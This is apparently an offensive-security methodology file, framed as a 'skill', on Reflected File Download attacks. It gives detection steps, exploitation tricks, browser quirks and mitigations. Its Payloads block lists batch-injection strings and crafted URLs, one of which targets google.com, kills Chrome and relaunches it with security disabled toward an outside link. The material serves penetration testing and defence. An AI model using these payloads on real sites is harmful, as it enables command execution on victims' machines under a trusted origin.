---
name: reflected-file-download
description: Reflected File Download (RFD). A trusted-origin endpoint reflects attacker input into a response with a controllable filename and extension, so the browser downloads an executable-looking file that appears to come from the trusted site, enabling command execution on the victim's host when opened. Triggers: JSON/API endpoints reflecting input, no Content-Disposition filename control, URLs allowing ;/batch extensions. Use when a trusted endpoint can be framed as a malicious download.
---

# reflected-file-download — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `reflected-file-download.md`

## Cross-references (full text lives in the sibling skill)

- `xssi-cross-site-script-inclusion.md` — primary home: `xssi` skill

## Cards

<!-- card:reflected-file-download.md -->
### ▸ Reflected File Download (RFD)
*source: `methodology/cards/vuln/reflected-file-download.md`*

# Reflected File Download (RFD)

`pentesting-web/reflected-file-download.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/reflected-file-download.md)

> A trusted site reflects attacker input into a downloadable response whose filename/extension the attacker controls via the URL, so the victim downloads e.g. setup.bat from the real domain and running it executes attacker commands.

## Fire when you see (fingerprints)
- JSON / JSONP API endpoints that echo input (callback params, error messages echoing invalid value/path, stored data fetched by id)
- Response header Content-Disposition: attachment WITHOUT a filename parameter
- Permissive routing / REST APIs that still reflect input for unknown paths
- Endpoints that accept extra path segments or path parameters (;) and still reflect
- Missing X-Content-Type-Options: nosniff on reflective JSON/text/plain responses
- Frameworks choosing response format from URL extension (e.g. Spring MVC)


## Detection
- Three requirements: input Reflected in body + attacker-controlled Filename from URL + browser forced to Download
- Send reflected values "||calc||, "&calc&, %0acalc%0a and check whether " | & or line feed return unencoded
- Note: JSON escapes " as \" but batch escapes with ^ not \, so \" still closes the quoted string in a .bat — backslash-escaped quotes may remain exploitable; \x22 char-escape avoids breakout
- Filename test: append path like /api/search/setup.bat?q=... and /api/search;/setup.bat;/setup.bat?q=... and confirm body still reflected
- Check headers: Content-Disposition: attachment without filename = worst case (download + name from URL); else download depends on Content-Type + MIME sniffing
- Confirm on current Windows browsers: verify downloaded file name, chosen extension, and that the command sits where the interpreter executes it


## Exploitation
- Batch command separators in reflected JSON value: & (run both), || (run on failure), && (run on success), unencoded 0x0a line feed (new command line)
- Validated JSONP callback alone runs one command, e.g. ?callback=calc (classically chained with a prior drive-by download whose filename the RFD file then runs)
- Extra / segments build executable filename on permissive routers; path parameters (;) ignored by Java Servlet containers but used by browsers to name the file
- Browser quirks: IE/Firefox name /api;/setup.bat as setup.bat; Chrome/Opera drop everything after last ; → api;/setup.bat;/setup.bat yields setup.bat everywhere except Safari
- Force download: Content-Disposition: attachment without filename; or rely on Content-Type (JSON/text/plain + non-printable chars + no nosniff triggers MIME-sniff download)


## Escalation
- Victim opens file → cmd.exe / Windows Script Host / mshta executes attacker commands as if from the trusted site (all browser indicators show trusted origin)


## Bypasses
- RFD works even when reflected value is correctly JSON/JS escaped — the file is interpreted by cmd.exe/WSH, not the browser
- nosniff and fixed Content-Disposition filename are the mitigations it defeats when absent


## Payloads
```
{"a":"rfd\"&calc&","b":"b"}
{"a":"rfd\"||calc||","b":"b"}
{"a":"rfd\"&calc&&mspaint&&","b":"b"}
{"a":"rfd[0x0a]calc[0x0a]","b":"b"}
https://target/api/search;/setup.bat;/setup.bat?q="||calc||
?callback=calc (JSONP one-command)
https://www.google.com/s;/ChromeSetup.bat;/ChromeSetup.bat?gs_ri=psy-ab&q="||taskkill /F /IM ch*|md||start chrome pi.vu/B2jk --disable-web-security --disable-popup-blocking||
Windows exts: .bat .cmd (cmd.exe); .js .jse .vbs .vbe .wsf .wsh (WSH); .hta (mshta.exe)
```


## Notes
- The <a download> vector now needs the link injected inside a page of the target origin — browsers honor download only for same-origin/blob:/data: URLs
- Spring MVC guidance (CVE-2015-5211): add Content-Disposition with safe filename f.txt for unrecognized extensions
- Mitigations: fixed safe filename on API responses, exact URL mapping (404 extra segments), encode don't escape, JSONP callback allowlist + custom header/CSRF token + nosniff


## Related
- XSSI / Cross-Site Script Inclusion (JSONP abuses)

---

